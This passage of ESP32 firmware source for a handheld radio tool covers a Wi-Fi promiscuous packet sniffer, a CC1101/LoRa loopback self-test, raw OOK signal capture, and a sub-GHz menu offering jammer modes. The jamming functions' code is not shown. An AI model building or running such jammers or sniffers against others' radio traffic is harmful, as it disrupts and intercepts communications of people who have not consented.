  wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
  esp_wifi_init(&cfg);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_NULL);
  esp_wifi_start();

  esp_wifi_set_channel(g.currentChannel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_rx_cb(snifferCallback);
  esp_wifi_set_promiscuous(true);
}

void switchChannel(struct SnifferGraph &g) {
  g.currentChannel++;
  if (g.currentChannel > 13) g.currentChannel = 1;
  esp_wifi_set_channel(g.currentChannel, WIFI_SECOND_CHAN_NONE);
}

void updateGraphData(struct SnifferGraph &g, uint8_t value) {
  for (int i = 0; i < MAX_POINTS - 1; i++) {
    g.graphData[i] = g.graphData[i + 1];
  }
  g.graphData[MAX_POINTS - 1] = value;
}



void setupSnifferGraph() {
  //initDisplay();
  initSniffer(sniffer);
}

void updateSnifferGraph() {
  unsigned long now = millis();

  if (now - sniffer.lastChannelSwitch >= 1000) {
    sniffer.lastChannelSwitch = now;
    switchChannel(sniffer);
  }

  if (now - sniffer.lastUpdate >= 200) {
    sniffer.lastUpdate = now;

    uint16_t pktCount = sniffer.packetCounter;
    uint8_t scaled = pktCount * 2;
    uint8_t value = min(scaled, (uint8_t)GRAPH_HEIGHT);

    updateGraphData(sniffer, value);
    drawGraph(sniffer, pktCount);

    sniffer.packetCounter = 0;
  }
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\restart-logic.ino"
#include "globals.h"
void restartesp() {
  // لو SELECT مضغوط → إعادة تشغيل
  if (digitalRead(BTN_SELECT) == LOW) {
    delay(200);
    restartDevice();
  }

  // لو BACK مضغوط → إلغاء
  if (digitalRead(BTN_BACK) == LOW) {
    delay(200);
    drawCancelledMessage();
    while (1); // توقف البرنامج
  }
}

void drawConfirmationUI() {
  u8g2.clearBuffer();

  // إطار رئيسي
  u8g2.drawRFrame(0, 0, 128, 64, 4); // إطار دائري خفيف

  // نص الرسالة
  u8g2.setFont(u8g2_font_6x13_tr);
  u8g2.drawStr(20, 20, "Are you sure you");
  u8g2.drawStr(20, 34, "want to restart?");

  // زر YES
  u8g2.drawBox(10, 45, 45, 15); // خلفية زر YES
  u8g2.setDrawColor(0); // لون النص داخل الزر
  u8g2.setFont(u8g2_font_6x13_tr);
  u8g2.drawStr(20, 56, "YES");
  u8g2.setDrawColor(1); // إعادة اللون الطبيعي

  // زر NO
  u8g2.drawFrame(70, 45, 45, 15); // إطار زر NO
  u8g2.drawStr(85, 56, "NO");

  u8g2.sendBuffer();
}

void drawCancelledMessage() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x13_tr);
  u8g2.drawStr(30, 30, "Cancelled!");
  u8g2.sendBuffer();
}

void restartDevice() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x13_tr);
  u8g2.drawStr(30, 30, "Restarting...");
  u8g2.sendBuffer();
  delay(1000);
  ESP.restart();
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\sub-ghz-menu.ino"
#include "globals.h"
void handlesubghzmenu() {
  const char* menuItems[] = {"READ", "READ RAW", "FREQUENCY ANALYZER", "JAMMER", "SAVED SIGNALS", "CC1101 READ", "CC1101 JAM", "LORA READ", "LORA JAM"};
  const int menuLength = sizeof(menuItems) / sizeof(menuItems[0]);
  const int visibleItems = 3;

  static int selectedItem = 0;
  static int scrollOffset = 0;

  static unsigned long lastInputTime = 0;

  if (millis() - lastInputTime > 150) {

  if (digitalRead(BTN_UP) == LOW) {
    selectedItem--;
    if (selectedItem < 0) selectedItem = menuLength - 1;
    scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
    lastInputTime = millis(); 
  }

  if (digitalRead(BTN_DOWN) == LOW) {
    selectedItem++;
    if (selectedItem >= menuLength) selectedItem = 0;
    scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
    lastInputTime = millis(); 
  }

  if (digitalRead(BTN_SELECT) == LOW) {
    switch (selectedItem) {
      case 0:
        cc1101Read();
        break;
      case 1:
        cc1101Read();
        break;
      case 2:
        subghzAutolockStep(-70);
        break;
      case 3:
        cc1101Jam();
        break;
      case 4:
        events_enqueue_command(String("{\"command\":\"files.list\"}"));
        break;
      case 5:
        cc1101Read();
        break;
      case 6:
        cc1101Jam();
        break;
      case 7:
        loraRead();
        break;
      case 8:
        loraJam();
        break;
    }
    lastInputTime = millis(); 
  }
  }
 

 
  
}



#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
#include "globals.h"
// Sub-GHz and control stubs (safe defaults)

#include <Arduino.h>
#include <Preferences.h>
#include <ArduinoJson.h>
#include "transceivers.h"

extern BLECharacteristic pStatusChar;
// extern CC1101 cc1101;
// extern CC1101 cc1101_2;
extern ELECHOUSE_CC1101 cc1101_driver_1;
extern ELECHOUSE_CC1101 cc1101_driver_2;
extern LLCC68 lora;
extern Adafruit_PN532 nfc;

extern Preferences prefs;
extern bool paired;
extern bool pairingMode;

// ── Sniffer runtime state ──
float sniffer_top_mhz = 433.0f;
float sniffer_bot_mhz = 400.0f;
int   sniffer_rssi_threshold = -80;
String sniffer_modulation = "OOK";
String sniffer_modulation_two = "2-FSK";
bool  sniffer_use_lora = false;

void notifyStatus(const char *s) {
  if (!s) return;
  size_t totalLen = strlen(s);
  if (pStatusChar && anyConnected) {
    // Keep every BLE GATT notification <= 180 bytes so phones negotiating
    // MTU 256 (253B max) or MTU 185 never truncate JSON responses.
    const size_t kMaxSingle = 180;
    if (totalLen <= kMaxSingle) {
      pStatusChar.setValue((uint8_t *)s, totalLen);
      pStatusChar.notify();
    } else {
      const size_t kSlice = 155;
      size_t chunks = (totalLen + kSlice - 1) / kSlice;
      for (size_t i = 0; i < chunks; i++) {
        size_t off = i * kSlice;
        size_t n = (totalLen - off > kSlice) ? kSlice : (totalLen - off);
        String pkt;
        pkt.reserve(16 + n);
        pkt += "CHK:";
        pkt += String(i);
        pkt += "/";
        pkt += String(chunks);
        pkt += ":";
        for (size_t k = 0; k < n; k++) pkt += s[off + k];
        pStatusChar.setValue((uint8_t *)pkt.c_str(), pkt.length());
        pStatusChar.notify();
        delay(25);
      }
    }
  }
  wifiCtrlSend(s);
  flipperBleSend(s);
}

void cc1101Read() {
  bool didScan = false;
  if (cc1101Tx) {
    cc1101Tx->scan_range();
    didScan = true;
  }
  if (cc1101Tx2) {
    cc1101Tx2->scan_range();
    didScan = true;
  }
  if (!didScan) {
    notifyStatus("cc1101:read:no-transceiver");
  }
}

// --- CC1101 connectivity checks -------------------------------------------------
// Use boot-time health flags (set during deviceSetup SPI reads) rather than
// getCC1101() which may return a cached true even when SPI is broken.
extern bool radioOk_cc1101_1;
extern bool radioOk_cc1101_2;
bool cc1101Connected()   { return radioOk_cc1101_1; }
bool cc1101_2Connected() { return radioOk_cc1101_2; }

// Convenience: true only if both modules are present
bool cc1101BothConnected() { return cc1101Connected() && cc1101_2Connected(); }

// Optionally notify current connection state over BLE status characteristic
void cc1101ReportConnectionStatus() {
  JsonDocument doc;
  doc["cc1101"]["primary"] = cc1101Connected() ? "connected" : "disconnected";
  doc["cc1101"]["secondary"] = cc1101_2Connected() ? "connected" : "disconnected";
  String json;
  serializeJson(doc, json);
  notifyStatus(json.c_str());
}

// Helper: dump ALL critical CC1101 registers for one driver instance
// CC1101RegDump struct is defined in globals.h

static CC1101RegDump readCC1101Regs(ELECHOUSE_CC1101 &drv, int gdo0pin) {
  CC1101RegDump d;
  d.iocfg2   = drv.SpiReadReg(0x00);
  d.iocfg0   = drv.SpiReadReg(0x02);
  d.pktctrl1 = drv.SpiReadReg(0x07);
  d.pktctrl0 = drv.SpiReadReg(0x08);
  d.pktlen   = drv.SpiReadReg(0x06);
  d.sync1    = drv.SpiReadReg(0x04);
  d.sync0    = drv.SpiReadReg(0x05);
  d.addr     = drv.SpiReadReg(0x09);
  d.channr   = drv.SpiReadReg(0x0A);
  d.fsctrl1  = drv.SpiReadReg(0x0B);
  d.fsctrl0  = drv.SpiReadReg(0x0C);
  d.freq2    = drv.SpiReadReg(0x0D);
  d.freq1    = drv.SpiReadReg(0x0E);
  d.freq0    = drv.SpiReadReg(0x0F);
  d.mdmcfg4  = drv.SpiReadReg(0x10);
  d.mdmcfg3  = drv.SpiReadReg(0x11);
  d.mdmcfg2  = drv.SpiReadReg(0x12);
  d.mdmcfg1  = drv.SpiReadReg(0x13);
  d.mdmcfg0  = drv.SpiReadReg(0x14);
  d.deviatn  = drv.SpiReadReg(0x15);
  d.mcsm1    = drv.SpiReadReg(0x17);
  d.mcsm0    = drv.SpiReadReg(0x18);
  d.frend1   = drv.SpiReadReg(0x21);
  d.frend0   = drv.SpiReadReg(0x22);
  d.fscal3   = drv.SpiReadReg(0x23);
  d.fscal2   = drv.SpiReadReg(0x24);
  d.fscal1   = drv.SpiReadReg(0x25);
  d.fscal0   = drv.SpiReadReg(0x26);
  d.agcctrl2 = drv.SpiReadReg(0x1B);
  d.agcctrl1 = drv.SpiReadReg(0x1C);
  d.agcctrl0 = drv.SpiReadReg(0x1D);
  d.marcstate= drv.SpiReadStatus(CC1101_MARCSTATE);
  d.txbytes  = drv.SpiReadStatus(CC1101_TXBYTES);
  d.rxbytes  = drv.SpiReadStatus(CC1101_RXBYTES);
  d.gdo0val  = digitalRead(gdo0pin);
  return d;
}

static void printCC1101Regs(const char *label, const CC1101RegDump &d) {
  Serial.printf("[Diag] %s register dump:\n", label);
  Serial.printf("[Diag]   IOCFG0=0x%02X IOCFG2=0x%02X PKTCTRL0=0x%02X PKTCTRL1=0x%02X PKTLEN=%d\n",
                d.iocfg0, d.iocfg2, d.pktctrl0, d.pktctrl1, d.pktlen);
  Serial.printf("[Diag]   FREQ2=0x%02X FREQ1=0x%02X FREQ0=0x%02X  CHANNR=%d\n",
                d.freq2, d.freq1, d.freq0, d.channr);
  Serial.printf("[Diag]   SYNC1=0x%02X SYNC0=0x%02X  ADDR=0x%02X\n", d.sync1, d.sync0, d.addr);
  Serial.printf("[Diag]   MDMCFG4=0x%02X MDMCFG3=0x%02X MDMCFG2=0x%02X MDMCFG1=0x%02X MDMCFG0=0x%02X\n",
                d.mdmcfg4, d.mdmcfg3, d.mdmcfg2, d.mdmcfg1, d.mdmcfg0);
  Serial.printf("[Diag]   DEVIATN=0x%02X FREND0=0x%02X FREND1=0x%02X FSCTRL1=0x%02X\n",
                d.deviatn, d.frend0, d.frend1, d.fsctrl1);
  Serial.printf("[Diag]   MCSM1=0x%02X MCSM0=0x%02X  AGC2=0x%02X AGC1=0x%02X AGC0=0x%02X\n",
                d.mcsm1, d.mcsm0, d.agcctrl2, d.agcctrl1, d.agcctrl0);
  Serial.printf("[Diag]   MARCSTATE=0x%02X TXBYTES=%d RXBYTES=%d GDO0=%d\n",
                d.marcstate, d.txbytes, d.rxbytes, d.gdo0val);
}

static void compareCC1101Regs(const CC1101RegDump &a, const CC1101RegDump &b) {
  bool match = true;
  #define CMP(field, name) if (a.field != b.field) { \
    Serial.printf("[Diag]   ** MISMATCH %s: #1=0x%02X  #2=0x%02X\n", name, a.field, b.field); \
    match = false; }
  CMP(iocfg0,   "IOCFG0");   CMP(iocfg2,   "IOCFG2");
  CMP(pktctrl0, "PKTCTRL0"); CMP(pktctrl1, "PKTCTRL1"); CMP(pktlen, "PKTLEN");
  CMP(sync1,    "SYNC1");    CMP(sync0,    "SYNC0");
  CMP(addr,     "ADDR");     CMP(channr,   "CHANNR");
  CMP(fsctrl1,  "FSCTRL1");
  CMP(freq2,    "FREQ2");    CMP(freq1,    "FREQ1");    CMP(freq0,  "FREQ0");
  CMP(mdmcfg4,  "MDMCFG4");  CMP(mdmcfg3, "MDMCFG3");  CMP(mdmcfg2,"MDMCFG2");
  CMP(mdmcfg1,  "MDMCFG1");  CMP(mdmcfg0, "MDMCFG0");
  CMP(deviatn,  "DEVIATN");
  CMP(frend0,   "FREND0");   CMP(frend1,   "FREND1");
  CMP(mcsm1,    "MCSM1");    CMP(mcsm0,    "MCSM0");
  CMP(agcctrl2, "AGCCTRL2"); CMP(agcctrl1, "AGCCTRL1"); CMP(agcctrl0,"AGCCTRL0");
  #undef CMP
  if (match) Serial.println("[Diag]   All config registers MATCH between #1 and #2.");
}

// Perform a single TX/RX attempt with the current radio settings.
// Returns true if CC1101 #2 receives the expected message.
static bool tryLoopback(const char *msg, int dwell_ms) {
  byte buf[64];
  int len = strlen(msg);

  // Flush both FIFOs
  cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_1.SpiStrobe(CC1101_SFTX);
  cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_2.SpiStrobe(CC1101_SFRX);

  // Arm RX — give it extra time to settle the PLL and sync detector
  cc1101_driver_2.SetRx();
  delay(50);

  // Timer-based send (bypasses GDO0)
  cc1101_driver_1.SendData((byte*)msg, len, dwell_ms);
  delay(dwell_ms + 50); // extra settle

  // Safe FIFO read — do NOT use ReceiveData() because the length byte
  // in the FIFO can be garbage (esp. in FSK with noise), causing a
  // stack buffer overflow if it exceeds sizeof(buf).
  byte rxBytes = cc1101_driver_2.SpiReadStatus(CC1101_RXBYTES) & 0x7F;
  Serial.printf("[SubGhzTest] tryLoopback: rxBytes=%d (msg len=%d, dwell=%d)\n", rxBytes, len, dwell_ms);
  if (rxBytes >= 1) {
    byte pktLen = cc1101_driver_2.SpiReadReg(CC1101_RXFIFO); // length byte
    if (pktLen > 0 && pktLen <= sizeof(buf) && pktLen <= rxBytes) {
      cc1101_driver_2.SpiReadBurstReg(CC1101_RXFIFO, buf, pktLen);
      cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
      cc1101_driver_2.SpiStrobe(CC1101_SFRX);
      if ((int)pktLen == len && memcmp(buf, msg, len) == 0) return true;
      Serial.printf("[SubGhzTest] Loopback: got %d bytes (expected %d), rxTotal=%d\n", pktLen, len, rxBytes);
    } else {
      // Garbage length byte — flush and move on
      Serial.printf("[SubGhzTest] Loopback: bad pktLen=%d rxBytes=%d — flushing\n", pktLen, rxBytes);
      cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
      cc1101_driver_2.SpiStrobe(CC1101_SFRX);
    }
  }
  return false;
}

// Perform radio loopback test with multiple configurations.
// Returns a JSON string for BLE response and sets *overall to pass/fail.
String performCc1101TestDetailed() {
  Serial.println("[SubGhzTest] ---- Radio loopback test START ----");
  digitalWrite(PN532SS_PIN, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  digitalWrite(LORA_NSS, HIGH);
  delay(2);

  bool spi1_ok = cc1101_driver_1.getCC1101();
  bool spi2_ok = cc1101_driver_2.getCC1101();
  Serial.printf("[SubGhzTest] CC1101 #1 SPI: %s  #2 SPI: %s\n",
                spi1_ok ? "OK" : "FAIL", spi2_ok ? "OK" : "FAIL");

  if (!spi1_ok || !spi2_ok) {
    Serial.println("[SubGhzTest] SPI FAIL — aborting");
    JsonDocument doc;
    doc["subghz_test"] = true;
    doc["overall"] = "fail";
    doc["spi1"] = spi1_ok ? "pass" : "fail";
    doc["spi2"] = spi2_ok ? "pass" : "fail";
    String r;
    serializeJson(doc, r);
    return r;
  }

  // ---- RSSI carrier-sense ----
  Serial.println("[SubGhzTest] --- RSSI carrier-sense ---");
  cc1101_driver_1.setCCMode(true);
  cc1101_driver_2.setCCMode(true);
  cc1101_driver_1.setGDO0(CC1101_1_GDO0);
  cc1101_driver_2.setGDO0(CC1101_2_GDO0);
  cc1101_driver_1.setMHZ(433.0);
  cc1101_driver_2.setMHZ(433.0);

  cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_2.SpiStrobe(CC1101_SFRX);
  cc1101_driver_2.SetRx();
  delay(30);

  byte rssi_base = cc1101_driver_2.SpiReadStatus(0x34);
  int  base_dbm = (rssi_base >= 128) ? ((int)rssi_base - 256)/2 - 74 : (int)rssi_base/2 - 74;

  // Transmit a carrier burst
  cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_1.SpiStrobe(CC1101_SFTX);
  byte fillBuf[60];
  memset(fillBuf, 0xAA, 60);
  cc1101_driver_1.SpiWriteReg(CC1101_TXFIFO, 60);
  cc1101_driver_1.SpiWriteBurstReg(CC1101_TXFIFO, fillBuf, 60);
  cc1101_driver_1.SpiStrobe(CC1101_STX);

  int max_dbm = -200;
  for (int i = 0; i < 80; i++) {
    byte r = cc1101_driver_2.SpiReadStatus(0x34);
    int d = (r >= 128) ? ((int)r - 256)/2 - 74 : (int)r/2 - 74;
    if (d > max_dbm) max_dbm = d;
    delayMicroseconds(100);
  }
  cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_1.SpiStrobe(CC1101_SFTX);

  int rssi_delta = max_dbm - base_dbm;
  bool rssi_ok = rssi_delta >= 6;
  Serial.printf("[SubGhzTest] RSSI: base=%d dBm  peak=%d dBm  delta=%d dB => %s\n",
                base_dbm, max_dbm, rssi_delta, rssi_ok ? "PASS" : "FAIL");

  // ---- Test 1: 2-FSK at 9.6 kbaud, 8 preamble bytes (ultra-conservative) ----
  Serial.println("[SubGhzTest] --- Test1: 2-FSK 9.6kbaud 8-byte preamble ---");
  // Hard-reset both CC1101s to POR defaults so no stale register config
  // bleeds in (m4RxBw, sync words, pktlen, etc.)
  cc1101_driver_1.SpiStrobe(CC1101_SRES);
  cc1101_driver_2.SpiStrobe(CC1101_SRES);
  delay(10);  // SRES needs ~1ms, give extra margin
  cc1101_driver_1.RegConfigSettings();
  cc1101_driver_2.RegConfigSettings();
  // Full reset to known state for FSK
  cc1101_driver_1.setCCMode(true);
  cc1101_driver_2.setCCMode(true);
  // CRITICAL: setCCMode leaves PKTLEN=0 (RegConfigSettings default).
  // In variable-length mode (LENGTH_CONFIG=01), PKTLEN is the MAX allowed
  // packet length.  With PKTLEN=0 the RX silently drops every packet.
  cc1101_driver_1.setPacketLength(61);
  cc1101_driver_2.setPacketLength(61);
  cc1101_driver_1.setGDO0(CC1101_1_GDO0);
  cc1101_driver_2.setGDO0(CC1101_2_GDO0);
  cc1101_driver_1.setModulation(0);  // 2-FSK
  cc1101_driver_2.setModulation(0);
  cc1101_driver_1.setDRate(9.6);
  cc1101_driver_2.setDRate(9.6);
  cc1101_driver_1.setDeviation(25.390625);  // explicit deviation for FSK
  cc1101_driver_2.setDeviation(25.390625);
  cc1101_driver_1.setRxBW(101.562500);      // RX bandwidth wide enough for deviation+baud
  cc1101_driver_2.setRxBW(101.562500);
  cc1101_driver_1.setPRE(4);  // 8 preamble bytes
  cc1101_driver_2.setPRE(4);
  cc1101_driver_1.setSyncMode(2);  // 16/16 sync word bits
  cc1101_driver_2.setSyncMode(2);
  cc1101_driver_1.setSyncWord(0xD3, 0x91);  // explicit sync word (POR default)
  cc1101_driver_2.setSyncWord(0xD3, 0x91);
  cc1101_driver_1.setMHZ(433.0);
  cc1101_driver_2.setMHZ(433.0);
  delay(10); // PLL settle

  // Dump registers for debugging
  {
    CC1101RegDump d1 = readCC1101Regs(cc1101_driver_1, CC1101_1_GDO0);
    CC1101RegDump d2 = readCC1101Regs(cc1101_driver_2, CC1101_2_GDO0);
    printCC1101Regs("Test1 TX (#1)", d1);
    printCC1101Regs("Test1 RX (#2)", d2);
    compareCC1101Regs(d1, d2);
  }

  // Try up to 3 times (timing-sensitive)
  bool test1 = false;
  for (int attempt = 0; attempt < 3 && !test1; attempt++) {
    test1 = tryLoopback("PING", 150);
    if (!test1) delay(20);
  }
  Serial.printf("[SubGhzTest] Test1 (2-FSK 9.6k): %s\n", test1 ? "PASS" : "FAIL");

  // ---- Test 2: 2-FSK at 100 kbaud (default setCCMode rate) ----
  Serial.println("[SubGhzTest] --- Test2: 2-FSK 100kbaud default ---");
  cc1101_driver_1.SpiStrobe(CC1101_SRES);
  cc1101_driver_2.SpiStrobe(CC1101_SRES);
  delay(10);
  cc1101_driver_1.RegConfigSettings();
  cc1101_driver_2.RegConfigSettings();
  cc1101_driver_1.setCCMode(true);  // resets to ~100 kbaud
  cc1101_driver_2.setCCMode(true);
  cc1101_driver_1.setPacketLength(61);
  cc1101_driver_2.setPacketLength(61);
  cc1101_driver_1.setGDO0(CC1101_1_GDO0);
  cc1101_driver_2.setGDO0(CC1101_2_GDO0);
  cc1101_driver_1.setModulation(0);
  cc1101_driver_2.setModulation(0);
  cc1101_driver_1.setDeviation(47.607422);  // default CC1101 deviation
  cc1101_driver_2.setDeviation(47.607422);
  cc1101_driver_1.setRxBW(203.125000);
  cc1101_driver_2.setRxBW(203.125000);
  cc1101_driver_1.setPRE(4);  // 8 preamble bytes for reliable sync
  cc1101_driver_2.setPRE(4);
  cc1101_driver_1.setSyncMode(2);  // 16/16 sync word bits
  cc1101_driver_2.setSyncMode(2);
  cc1101_driver_1.setSyncWord(0xD3, 0x91);
  cc1101_driver_2.setSyncWord(0xD3, 0x91);
  cc1101_driver_1.setMHZ(433.0);
  cc1101_driver_2.setMHZ(433.0);
  delay(10);

  bool test2 = false;
  for (int attempt = 0; attempt < 3 && !test2; attempt++) {
    test2 = tryLoopback("PING", 50);
    if (!test2) delay(20);
  }
  Serial.printf("[SubGhzTest] Test2 (2-FSK 100k): %s\n", test2 ? "PASS" : "FAIL");

  // ---- Test 3: ASK at 9.6 kbaud ----
  Serial.println("[SubGhzTest] --- Test3: ASK 9.6kbaud ---");
  cc1101_driver_1.SpiStrobe(CC1101_SRES);
  cc1101_driver_2.SpiStrobe(CC1101_SRES);
  delay(10);
  cc1101_driver_1.RegConfigSettings();
  cc1101_driver_2.RegConfigSettings();
  cc1101_driver_1.setCCMode(true);
  cc1101_driver_2.setCCMode(true);
  cc1101_driver_1.setPacketLength(61);
  cc1101_driver_2.setPacketLength(61);
  cc1101_driver_1.setGDO0(CC1101_1_GDO0);
  cc1101_driver_2.setGDO0(CC1101_2_GDO0);
  cc1101_driver_1.setModulation(2);  // ASK
  cc1101_driver_2.setModulation(2);
  cc1101_driver_1.setDRate(9.6);
  cc1101_driver_2.setDRate(9.6);
  cc1101_driver_1.setPRE(4);
  cc1101_driver_2.setPRE(4);
  cc1101_driver_1.setSyncMode(2);
  cc1101_driver_2.setSyncMode(2);
  cc1101_driver_1.setSyncWord(0xD3, 0x91);
  cc1101_driver_2.setSyncWord(0xD3, 0x91);
  cc1101_driver_1.setMHZ(433.0);
  cc1101_driver_2.setMHZ(433.0);

  bool test3 = tryLoopback("PING", 100);
  Serial.printf("[SubGhzTest] Test3 (ASK 9.6k):   %s\n", test3 ? "PASS" : "FAIL");

  // ---- Test 4: LoRa TX verification (single module, no loopback) ----
  Serial.println("[SubGhzTest] --- Test4: LoRa TX verify ---");
  bool test_lora = false;
  extern bool radioOk_lora;
  if (radioOk_lora) {
    // Put CC1101 radios to IDLE so they don't interfere with shared SPI lines
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    digitalWrite(CC1101_2_CS, HIGH);  // ensure CC1101 #2 CS is de-asserted
    delay(10);

    int16_t loraState = loraSmartBegin(915.0f);
    if (loraState == RADIOLIB_ERR_NONE) {
      Serial.println("[SubGhzTest] LoRa begin OK");
      lora.clearIrqFlags(RADIOLIB_SX126X_IRQ_ALL);
      byte testPayload[] = { 'L','O','R','A','_','T','E','S','T' };
      int16_t txState = lora.startTransmit(testPayload, sizeof(testPayload));
      if (txState == RADIOLIB_ERR_NONE) {
        unsigned long t0 = millis();
        while (millis() - t0 < 900) {
          uint32_t irq = lora.getIrqFlags();
          if (irq != 0xFFFF && (irq & RADIOLIB_SX126X_IRQ_TX_DONE)) { test_lora = true; break; }
          delay(5);
        }
        lora.finishTransmit();
      }
      Serial.printf("[SubGhzTest] LoRa TX_DONE=%s\n", test_lora ? "YES" : "NO");
      lora.standby();
    } else {
      Serial.printf("[SubGhzTest] LoRa begin FAIL (state=%d)\n", loraState);
    }
    digitalWrite(LORA_NSS, HIGH);
  } else {
    Serial.println("[SubGhzTest] LoRa not connected — skipped");
  }
  Serial.printf("[SubGhzTest] Test4 (LoRa TX):    %s\n", radioOk_lora ? (test_lora ? "PASS" : "FAIL") : "NC");

  // ---- Summary ----
  bool overall = test1 || test2 || test3;
  Serial.println("[SubGhzTest] ============ SUMMARY ============");
  Serial.printf("[SubGhzTest]   RSSI:             %s (delta %d dB)\n", rssi_ok ? "PASS" : "FAIL", rssi_delta);
  Serial.printf("[SubGhzTest]   2-FSK  9.6kbaud:  %s\n", test1 ? "PASS" : "FAIL");
  Serial.printf("[SubGhzTest]   2-FSK 100kbaud:   %s\n", test2 ? "PASS" : "FAIL");
  Serial.printf("[SubGhzTest]   ASK    9.6kbaud:  %s\n", test3 ? "PASS" : "FAIL");
  Serial.printf("[SubGhzTest]   LoRa TX:          %s\n", radioOk_lora ? (test_lora ? "PASS" : "FAIL") : "NC");
  Serial.printf("[SubGhzTest] Final: %s\n", overall ? "PASS" : "FAIL");
  Serial.println("[SubGhzTest] ---- Radio loopback test END ----");

  // Restore default ASK modulation for normal operation
  cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_1.SpiStrobe(CC1101_SFRX);
  cc1101_driver_2.SpiStrobe(CC1101_SFRX);
  cc1101_driver_1.SpiStrobe(CC1101_SFTX);
  cc1101_driver_2.SpiStrobe(CC1101_SFTX);
  cc1101_driver_1.RegConfigSettings();
  cc1101_driver_2.RegConfigSettings();
  cc1101_driver_1.setCCMode(true);
  cc1101_driver_2.setCCMode(true);
  cc1101_driver_1.setPacketLength(61);
  cc1101_driver_2.setPacketLength(61);
  cc1101_driver_1.setGDO0(CC1101_1_GDO0);
  cc1101_driver_2.setGDO0(CC1101_2_GDO0);
  cc1101_driver_1.setModulation(2);
  cc1101_driver_2.setModulation(2);
  cc1101_driver_1.setMHZ(433.92);
  cc1101_driver_2.setMHZ(433.92);
  cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
  cc1101_driver_2.SpiStrobe(CC1101_SIDLE);

  // Build JSON BLE response (starts with '{' so Kotlin forwards as JSON)
  JsonDocument doc;
  doc["subghz_test"] = true;
  doc["overall"] = overall ? "pass" : "fail";
  doc["rssi"] = rssi_ok ? "pass" : "fail";
  doc["rssi_delta"] = rssi_delta;
  doc["fsk_slow"] = test1 ? "pass" : "fail";
  doc["fsk_fast"] = test2 ? "pass" : "fail";
  doc["ask_slow"] = test3 ? "pass" : "fail";
  doc["lora"] = radioOk_lora ? (test_lora ? "pass" : "fail") : "nc";
  String r;
  serializeJson(doc, r);
  return r;
}

// Legacy wrapper — returns bool for backward compat
bool performCc1101Test() {
  String result = performCc1101TestDetailed();
  return result.startsWith("subghz.test:ok");
}

void loraRead() {
  if (!loraTx) {
    notifyStatus("lora:read:no-transceiver");
    return;
  }
  loraTx->scan_range();
}

// ────────────────────────────────────────────────────────────────
// cc1101SnifferRead — Packet sniffer for CC1101 radios
// Supports:
//   "NONE" — skip this radio entirely
//   "AUTO" — at each RSSI hit with no data, try every modulation
//   any specific mod — use only that modulation
// Only one radio may run in AUTO at a time (first one wins).
// ────────────────────────────────────────────────────────────────

// All modulations AUTO mode tries in order
static const char* const AUTO_MODS[] = {"OOK", "2-FSK", "GFSK", "MSK"};
static const int          AUTO_MODS_COUNT = 4;

static void applySnifferMod(ELECHOUSE_CC1101 &drv, const char* mod) {
  if (strcmp(mod, "2-FSK") == 0 || strcmp(mod, "FSK") == 0) drv.setModulation(0);
  else if (strcmp(mod, "GFSK") == 0)                        drv.setModulation(1);
  else if (strcmp(mod, "MSK")  == 0)                        drv.setModulation(4);
  else                                                       drv.setModulation(2); // OOK/ASK
}

// Try to read packet bytes from the FIFO after the radio has had dwell time.
// Returns number of bytes placed in buf (0 = nothing captured).
static int tryReadFifo(ELECHOUSE_CC1101 &drv, uint8_t *buf, int bufLen) {
  byte rxBytes = drv.SpiReadStatus(CC1101_RXBYTES) & 0x7F;
  if (rxBytes >= 2) {
    byte len = drv.SpiReadReg(CC1101_RXFIFO);
    if (len > 0 && len <= (byte)bufLen && len <= (rxBytes - 1)) {
      drv.SpiReadBurstReg(CC1101_RXFIFO, buf, len);
      return (int)len;
    }
  } else if (rxBytes == 1) {
    buf[0] = drv.SpiReadReg(CC1101_RXFIFO);
    return 1;
  }
  return 0;
}

// Capture raw OOK microsecond pulse widths (+HIGH / -LOW) via GDO0 async mode
static int captureRawPulseTimings(ELECHOUSE_CC1101 &drv, int gdo0pin, int *outTimings, int maxEdges) {
  if (!outTimings || maxEdges <= 0) return 0;
  drv.SpiStrobe(CC1101_SIDLE);
  drv.SpiWriteReg(0x00, 0x0D); // IOCFG0 = 0x0D (async serial OOK demodulated data)
  drv.SpiWriteReg(0x08, 0x32); // PKTCTRL0 = 0x32 (async serial mode)
  pinMode(gdo0pin, INPUT);
  drv.SetRx();

  int edges = 0;
  int cur = digitalRead(gdo0pin);
  unsigned long edgeStart = micros();
  unsigned long capStart = edgeStart;
  while ((micros() - capStart) < 22000UL && edges < maxEdges) {
    int nxt = digitalRead(gdo0pin);
    if (nxt != cur) {
      unsigned long nowUs = micros();
      long dur = (long)(nowUs - edgeStart);
      if (dur >= 80 && dur <= 20000) {
        outTimings[edges++] = cur ? (int)dur : -(int)dur;
      }
      cur = nxt;
      edgeStart = nowUs;
    }
  }
  drv.SpiStrobe(CC1101_SIDLE);
  drv.RegConfigSettings();
  drv.SpiWriteReg(0x00, 0x06); // restore default sync/packet GDO0
  return edges;
}

static void cc1101SnifferSweep(ELECHOUSE_CC1101 &drv, int gdo0pin, RadioModule moduleId,
